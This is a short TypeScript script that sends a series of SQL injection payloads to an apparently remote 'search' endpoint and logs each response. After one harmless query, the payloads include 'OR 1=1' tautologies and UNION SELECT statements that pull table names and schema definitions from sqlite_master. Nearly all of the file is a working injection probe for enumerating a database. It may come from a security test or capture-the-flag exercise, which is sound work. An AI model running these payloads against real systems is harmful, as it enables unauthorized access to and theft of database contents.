import { boot, call } from "./bb_client.ts";
await boot();
const tests = [
  "cpu",
  "' OR 1=1 --",
  "%' OR 1=1 --",
  "x' UNION SELECT 1,2,3 --",
  "x' UNION SELECT name, type, sql FROM sqlite_master --",
  "x' UNION SELECT name, sql, 1 FROM sqlite_master WHERE type='table' --",
  "x' UNION SELECT 1, name, sql FROM sqlite_master --",
];
for (const q of tests) {
  const r = await call("search", { q });
  console.log("=== Q:", q);
  console.log(JSON.stringify(r.out || r).slice(0, 1500));
}
